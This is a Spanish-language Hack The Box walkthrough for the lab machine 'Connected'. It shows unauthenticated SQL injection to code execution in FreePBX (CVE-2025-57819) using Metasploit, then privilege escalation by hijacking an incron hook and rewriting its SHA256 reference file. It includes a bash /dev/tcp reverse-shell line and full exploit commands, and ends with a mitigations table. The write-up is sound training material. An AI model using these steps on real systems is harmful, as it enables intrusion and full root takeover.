---
title: "HTB Walkthrough: Connected"
date: 2026-06-09
draft: false
description: "Walkthrough completo de la máquina Connected en Hack The Box. Dificultad Easy, Linux (CentOS/FreePBX). Inyección SQL no autenticada en FreePBX ajax.php (CVE-2025-57819) inyecta un cronjob mediante Metasploit y devuelve shell como el usuario asterisk. La escalada de privilegios abusa de un dispatcher de hooks activado por incron (sysadmin_manager) que valida la integridad de los hooks con SHA256 — pero asterisk puede escribir tanto el script del hook como el archivo module.sig que contiene el hash de referencia, haciendo la comprobación trivialmente bypasseable."
tags: ["HackTheBox", "Linux", "Easy", "FreePBX", "CVE-2025-57819", "SQLInjection", "RCE", "Metasploit", "Incron", "PrivilegeEscalation", "HashBypass", "writeups"]
categories: ["HTB Walkthroughs"]
series: ["HackTheBox CPTS"]
---

{{< lead >}}
Walkthrough de **Connected** en Hack The Box. Dificultad **Easy**, **Linux** (CentOS, FreePBX). El panel web expone **FreePBX 16.0.40.7**, vulnerable al **CVE-2025-57819** — una inyección SQL no autenticada en `ajax.php` que escala a ejecución remota de código mediante la inyección de un cronjob y devuelve una shell como `asterisk`. La escalada de privilegios aprovecha `incron`: un dispatcher de hooks (`sysadmin_manager`) ejecuta hooks como root tras validar su SHA256 contra `module.sig`, pero `asterisk` puede escribir **tanto** el hook como el archivo de firma — por lo que actualizar ambos simultáneamente bypasea completamente la validación. Un simple `touch` en el directorio monitorizado dispara el hook como root.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}Linux{{< /badge >}}
{{< badge >}}Easy{{< /badge >}}

---

## 🗺️ Machine Info

| Campo | Detalle |
|-------|---------|
| **Nombre** | Connected |
| **SO** | Linux (CentOS — FreePBX) |
| **Dificultad** | Easy |
| **IP** | 10.129.11.136 |
| **vhosts** | `connected.htb` |
| **Técnicas** | CVE-2025-57819 (FreePBX SQLi sin auth → RCE) · inyección de cronjob con Metasploit · hijacking de hook de incron · bypass de validación SHA256 |

---

## 1. Reconocimiento

### 1.1 Escaneo de Puertos

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.11.136
```

```
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

```bash
echo "10.129.11.136 connected.htb" >> /etc/hosts
```

### 1.2 Identificación del Servicio Web

Visitando `http://connected.htb` encontramos un panel de login de **FreePBX 16.0.40.7** — una distribución open-source de PBX (centralita telefónica) basada en Asterisk.

> **🔍 Hallazgo clave:** FreePBX 16.0.40.7 está afectado por el **CVE-2025-57819** — una inyección SQL no autenticada en `ajax.php` que escala a ejecución remota de código inyectando una entrada en el cron. No se requieren credenciales.

---

## 2. Explotación — CVE-2025-57819 (FreePBX SQLi → RCE)

### 2.1 Cómo funciona

El endpoint `ajax.php` acepta parámetros que se interpolan directamente en consultas SQL sin sanear. Un atacante sin autenticación puede escribir datos arbitrarios en la base de datos — incluyendo una entrada de cronjob que el sistema ejecuta periódicamente. El módulo de Metasploit automatiza la cadena completa: inyecta el cronjob, espera a que se dispare y limpia el rastro al finalizar.

### 2.2 Metasploit

```bash
msf6 > search CVE-2025-57819
```

```
0  exploit/unix/http/freepbx_unauth_sqli_to_rce  2025-08-28  excellent  Yes
   FreePBX ajax.php unauthenticated SQLi to RCE
```

```bash
msf6 > use exploit/unix/http/freepbx_unauth_sqli_to_rce
msf6 exploit(...) > set RHOSTS connected.htb
msf6 exploit(...) > set LHOST tun0
msf6 exploit(...) > check
```

```
[+] 10.129.11.136:80 - The target is vulnerable. Detected SQL injection
```

```bash
msf6 exploit(...) > run
```

```
[*] Started reverse TCP handler on 10.10.14.211:4444
[+] Created cronjob with job name: 'kLlpMI'
[*] Waiting for cronjob to trigger...
[*] Sending stage (3090404 bytes) to 10.129.11.136
[*] Meterpreter session 1 opened (10.10.14.211:4444 -> 10.129.11.136:50952)
[+] Cronjob removed, happy hacking!

(Meterpreter 1)(/home/asterisk) >
```

Shell como `asterisk`.

### 2.3 Mejora a TTY interactiva

```bash
(Meterpreter 1) > shell
python -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
reset
export TERM=xterm
```

---

## 3. User Flag

> 🔑 User flag obtenida.

---

## 4. Escalada de Privilegios — Incron Hook Hijacking con Bypass SHA256

### 4.1 Enumeración de incron

```bash
[asterisk@connected ~]$ cat /etc/incron.d/*
```

```
/var/spool/asterisk/sysadmin/vpnget         IN_CLOSE_WRITE  /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE  /usr/sbin/sysadmin_portmgmt
/usr/local/asterisk/incron                  IN_CLOSE_WRITE  /usr/bin/sysadmin_manager --local $#
/var/spool/asterisk/incron                  IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE  /usr/bin/sysadmin_manager $#
```

> **💡 ¿Qué es incron?** `incron` es similar a `cron`, pero lanza tareas por **eventos del sistema de archivos** (usando `inotify`) en lugar de por horario. `IN_CLOSE_WRITE` se dispara cuando un archivo se cierra tras ser escrito. Escribir cualquier archivo en `/var/spool/asterisk/incron/` invoca `sysadmin_manager` como root.

### 4.2 Análisis de `sysadmin_manager`

```bash
[asterisk@connected ~]$ cat /usr/bin/sysadmin_manager
```

El script realiza tres pasos:

1. Valida la **firma GPG** del módulo.
2. Comprueba el **hash SHA256** del hook contra el valor almacenado en `module.sig`.
3. Si ambas validaciones pasan, ejecuta el hook **como root**.

A primera vista parece seguro. El fallo crítico: `asterisk` tiene **permisos de escritura tanto sobre el hook como sobre `module.sig`** que almacena el hash de referencia. Como el atacante controla ambos lados de la comparación, la validación es inútil.

### 4.3 Identificación del hook escribible

```bash
[asterisk@connected ~]$ ls -la /var/www/html/admin/modules/ucp/hooks/
```

El hook `logrotate` es escribible por `asterisk` y está referenciado en `module.sig` con su hash SHA256.

### 4.4 Explotación — paso a paso

**Paso 1 — Backup del hook original:**

```bash
cp /var/www/html/admin/modules/ucp/hooks/logrotate \
   /var/www/html/admin/modules/ucp/hooks/logrotate.bak
```

**Paso 2 — Reemplazar con una reverse shell:**

```bash
echo '#!/bin/bash' > /var/www/html/admin/modules/ucp/hooks/logrotate
echo 'bash -i >& /dev/tcp/10.10.14.211/4446 0>&1' \
  >> /var/www/html/admin/modules/ucp/hooks/logrotate
```

**Paso 3 — Calcular el nuevo SHA256 del hook malicioso:**

```bash
NEW_HASH=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}')
```

**Paso 4 — Actualizar `module.sig` con el nuevo hash:**

```bash
sed -i "s/hooks\/logrotate = .*/hooks\/logrotate = $NEW_HASH/" \
    /var/www/html/admin/modules/ucp/module.sig
```

**Verificación — ambos hashes deben coincidir:**

```bash
grep "logrotate" /var/www/html/admin/modules/ucp/module.sig
# hooks/logrotate = 10dfbb59806a3e0b152e2d280aadea2cbe8dfee400235a505008d05a4fb931b8

sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate
# 10dfbb59806a3e0b152e2d280aadea2cbe8dfee400235a505008d05a4fb931b8
```

La validación pasará porque nosotros controlamos la referencia.

**Paso 5 — Listener y disparo del incron:**

```bash
# En nuestra máquina atacante
nc -lvnp 4446
```

```bash
# En la shell de asterisk — crear el archivo que activa el incron
touch /var/spool/asterisk/incron/ucp.logrotate
```

> **¿Por qué funciona el `touch`?** La regla de incron monitoriza `/var/spool/asterisk/incron/` con `IN_CLOSE_WRITE`. Al crear o modificar cualquier archivo ahí, `incron` invoca `sysadmin_manager` con el nombre del archivo como argumento. El manager lee el módulo `ucp`, valida el `module.sig` (que ahora contiene nuestro hash) y ejecuta el hook `logrotate` — nuestra reverse shell — como root.

```
Connection received on 10.129.11.136
[root@connected /]# id
uid=0(root) gid=0(root) groups=0(root)
```

---

## 5. Root Flag

> 🏁 Root flag obtenida.

---

## 6. Resumen del Vector de Ataque

```
Puerto 80/443 → FreePBX 16.0.40.7
       ↓
CVE-2025-57819 — SQLi no autenticada en ajax.php
Metasploit inyecta cronjob → shell como asterisk
       ↓
/etc/incron.d → sysadmin_manager ejecuta hooks como root
       ↓
asterisk puede escribir el hook logrotate Y module.sig
→ Bypass SHA256: actualizar ambos a la vez
       ↓
touch /var/spool/asterisk/incron/ucp.logrotate → dispara incron
sysadmin_manager valida hash (que nosotros controlamos) → ejecuta hook como root
→ Reverse shell como root
```

---

## 7. Mitigaciones

| Vector de ataque | Mitigación |
|------------------|------------|
| CVE-2025-57819 (FreePBX SQLi) | Actualizar FreePBX a una versión parcheada; usar prepared statements en todas las consultas |
| Hook y `module.sig` escribibles por el mismo usuario | Separar la propiedad: los archivos de firma deben ser propiedad de root y no escribibles por el usuario de la aplicación |
| Validación SHA256 auto-referencial | La integridad solo importa si el atacante **no controla** el archivo de referencia; usar firmas GPG con la clave privada custodiada exclusivamente por root |
| Incron ejecuta hooks como root sin aislamiento | Usar namespaces o chroot para aislar la ejecución de hooks; auditar regularmente los archivos monitorizados por incron |
